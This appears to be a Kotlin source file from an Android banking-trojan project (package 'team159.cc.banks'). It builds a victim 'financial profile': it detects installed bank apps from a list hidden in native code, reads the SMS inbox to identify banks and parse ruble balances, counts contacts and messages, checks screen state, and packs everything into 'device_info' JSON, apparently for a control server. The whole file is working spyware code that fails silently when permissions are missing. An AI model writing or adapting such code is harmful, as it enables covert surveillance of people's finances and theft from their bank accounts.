package team159.cc.banks

import android.content.Context
import android.provider.ContactsContract
import android.provider.Telephony

/**
 * Собирает финансовый профиль устройства:
 *  1. Установленные банки + другие категории интересных приложений;
 *  2. Банки по отправителям входящих SMS + парсинг балансов;
 *  3. Количество контактов и SMS.
 * Без READ_SMS и READ_CONTACTS соответствующие части тихо возвращают 0/пусто.
 */
object BankDetector {

    private const val INBOX_LIMIT = 200

    private val KNOWN_PACKAGES: Map<String, String> by lazy {
        val arr = team159.cc.NativeData.bankPackages()
        LinkedHashMap<String, String>(arr.size / 3).also { map ->
            var i = 0
            while (i + 2 < arr.size) { map[arr[i]] = arr[i + 1]; i += 3 }
        }
    }

    private val PKG_IS_BANK: Set<String> by lazy {
        val arr = team159.cc.NativeData.bankPackages()
        buildSet { var i = 0; while (i + 2 < arr.size) { if (arr[i + 2] == "1") add(arr[i]); i += 3 } }
    }

    private val KNOWN_SENDERS: Map<String, String> by lazy {
        val arr = team159.cc.NativeData.bankSenders()
        LinkedHashMap<String, String>(arr.size / 2).also { map ->
            var i = 0
            while (i + 1 < arr.size) { map[arr[i]] = arr[i + 1]; i += 2 }
        }
    }

    private val BALANCE_REGEX: Regex by lazy {
        Regex(team159.cc.NativeData.balancePattern())
    }

    data class DeviceProfile(
        val banks: List<String>,
        val balances: List<Pair<String, String>>,
        val apps: List<String>,
        val smsCount: Int,
        val contactsCount: Int,
    )

    /** JSON: device_info с банками, балансами, приложениями, статистикой. */
    fun collectJson(context: Context): String {
        val profile = collect(context)
        val sb = StringBuilder("{\"type\":\"device_info\"")

        sb.append(",\"banks\":[")
        profile.banks.forEachIndexed { i, b ->
            if (i > 0) sb.append(',')
            sb.append('"').append(b.jsonEscape()).append('"')
        }
        sb.append("]")

        sb.append(",\"balances\":[")
        profile.balances.forEachIndexed { i, (bank, amount) ->
            if (i > 0) sb.append(',')
            sb.append("{\"bank\":\"").append(bank.jsonEscape())
                .append("\",\"amount\":\"").append(amount.jsonEscape()).append("\"}")
        }
        sb.append("]")

        sb.append(",\"apps\":[")
        profile.apps.forEachIndexed { i, a ->
            if (i > 0) sb.append(',')
            sb.append('"').append(a.jsonEscape()).append('"')
        }
        sb.append("]")

        sb.append(",\"sms_count\":").append(profile.smsCount)
        sb.append(",\"contacts\":").append(profile.contactsCount)
        try {
            val pm = context.getSystemService(android.content.Context.POWER_SERVICE) as android.os.PowerManager
            val isScreenOn = pm.isInteractive
            sb.append(",\"screen_on\":").append(if (isScreenOn) "true" else "false")
        } catch (_: Exception) {}


        return sb.append("}").toString()
    }

    private fun collect(context: Context): DeviceProfile {
        val installed = installedApps(context)
        val smsPairs = readBankSms(context)

        val banks = LinkedHashSet<String>()
        banks.addAll(installed.banks)
        banks.addAll(smsPairs.map { it.first })

        val balances = smsPairs.filter { it.second != null }
            .map { it.first to it.second!! }

        return DeviceProfile(
            banks = banks.toList(),
            balances = balances,
            apps = installed.apps,
            smsCount = countSms(context),
            contactsCount = countContacts(context),
        )
    }

    private data class InstalledResult(val banks: List<String>, val apps: List<String>)

    private fun installedApps(context: Context): InstalledResult {
        return try {
            val packages = context.packageManager.getInstalledPackages(0)
                .mapTo(HashSet()) { it.packageName }
            val banks = mutableListOf<String>()
            val apps = mutableListOf<String>()
            val seen = mutableSetOf<String>()
            for ((pkg, label) in KNOWN_PACKAGES) {
                if (pkg !in packages) continue
                if (label in seen) continue
                seen.add(label)
                if (pkg in PKG_IS_BANK) banks.add(label) else apps.add(label)
            }
            InstalledResult(banks, apps)
        } catch (_: Exception) {
            InstalledResult(emptyList(), emptyList())
        }
    }

    /** Банк → баланс (null, если сумма не найдена). Курсор DESC → свежее SMS выигрывает. */
    private fun readBankSms(context: Context): List<Pair<String, String?>> {
        val byBank = LinkedHashMap<String, String?>()
        try {
            context.contentResolver.query(
                Telephony.Sms.Inbox.CONTENT_URI,
                arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY),
                null,
                null,
                "${Telephony.Sms.DATE} DESC",
            )?.use { cursor ->
                var count = 0
                while (cursor.moveToNext() && count < INBOX_LIMIT) {
                    count++
                    val bank = bankForSender(cursor.getString(0) ?: "") ?: continue
                    if (byBank.containsKey(bank)) continue
                    // Fix 5: only mark bank as seen when a balance is actually found;
                    // otherwise keep scanning older SMS from the same bank.
                    val balance = parseBalance(cursor.getString(1) ?: "")
                    if (balance != null) byBank[bank] = balance
                }
            }
        } catch (_: Exception) {
            return emptyList()
        }
        return byBank.toList()
    }

    private fun countSms(context: Context): Int {
        return try {
            context.contentResolver.query(
                Telephony.Sms.CONTENT_URI,
                arrayOf(Telephony.Sms._ID),
                null, null, null,
            )?.use { it.count } ?: 0
        } catch (_: Exception) {
            0
        }
    }

    private fun countContacts(context: Context): Int {
        return try {
            context.contentResolver.query(
                ContactsContract.Contacts.CONTENT_URI,
                arrayOf(ContactsContract.Contacts._ID),
                null, null, null,
            )?.use { it.count } ?: 0
        } catch (_: Exception) {
            0
        }
    }

    private fun bankForSender(address: String): String? {
        val normalized = address.trim().lowercase()
        return KNOWN_SENDERS[normalized]
    }

    private fun parseBalance(body: String): String? {
        val match = BALANCE_REGEX.find(body) ?: return null
        val digits = match.groupValues[1].replace(Regex("[\\s ]"), "")
        if (digits.isEmpty()) return null
        return "$digits ₽"
    }

    private fun String.jsonEscape(): String = buildString(length) {
        for (c in this@jsonEscape) {
            when (c) {
                '\\' -> append("\\\\")
                '"' -> append("\\\"")
                '\n' -> append("\\n")
                '\r' -> append("\\r")
                '\t' -> append("\\t")
                else -> if (c < ' ') append(String.format("\\u%04x", c.code)) else append(c)
            }
        }
    }
}
